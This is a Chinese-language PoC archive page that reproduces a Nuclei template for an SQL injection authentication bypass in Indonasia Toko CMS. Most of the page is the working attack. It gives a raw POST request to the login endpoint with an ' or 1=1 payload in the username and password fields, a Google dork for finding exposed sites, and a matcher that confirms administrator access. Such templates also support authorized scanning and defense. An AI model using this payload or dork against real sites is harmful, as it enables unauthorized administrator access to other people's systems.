---
title: 'indonasia-toko-cms-sql: Indonasia Toko CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Indonasia Toko CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/indonasia-toko-cms-sql.yaml
biupoc_url: https://poc.biu.life/ti/QnjRR2T5Mood5vwwYvSO6s6U98rDCJcrgT06agvx0mLaYNqqVcq7H1ksmhUBWeDwzDMwPV5XPkFrQAu9VmAdId_CmqgLd9TXnw
references:
- https://cxsecurity.com/issue/WLB-2019030008
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
- https://cxsecurity.com/author/Negat1ve1337/1/
---

# indonasia-toko-cms-sql: Indonasia Toko CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QnjRR2T5Mood5vwwYvSO6s6U98rDCJcrgT06agvx0mLaYNqqVcq7H1ksmhUBWeDwzDMwPV5XPkFrQAu9VmAdId_CmqgLd9TXnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Indonasia Toko CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Indonesia Toko CMS is susceptible to SQL Injection in its login system, enabling attackers to exploit vulnerabilities and bypass authentication by injecting malicious SQL code.

## PoC

```yaml
id: indonasia-toko-cms-sql

info:
  name: Indonasia Toko CMS - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    Indonesia Toko CMS is susceptible to SQL Injection in its login system, enabling attackers to exploit vulnerabilities and bypass authentication by injecting malicious SQL code.
  reference:
    - https://cxsecurity.com/issue/WLB-2019030008
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:"index.php?mnu=login"
  tags: sqli,toko,cms,vuln

http:
  - raw:
      - |
        POST /index.php?mnu=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user=%27+or+1%3D1+limit+1+--+-%2B&pass=%27+or+1%3D1+limit+1+--+-%2B&Login=Login

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "alert('Administrator"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f130a188ca908ae017265e8e5cafc047a117bfee347b14aa13b00a925f2b6fa10221009e45bfad970fbc1f2e2bb13d6da3e3faa649ddf46e366f555caaa704929f17e5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_indonasia-toko-cms-sql-indonasia-toko-cms-sql-injection.yaml`](../../pocs/2025/2025_indonasia-toko-cms-sql-indonasia-toko-cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/indonasia-toko-cms-sql.yaml
- https://cxsecurity.com/issue/WLB-2019030008
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
- https://cxsecurity.com/author/Negat1ve1337/1/
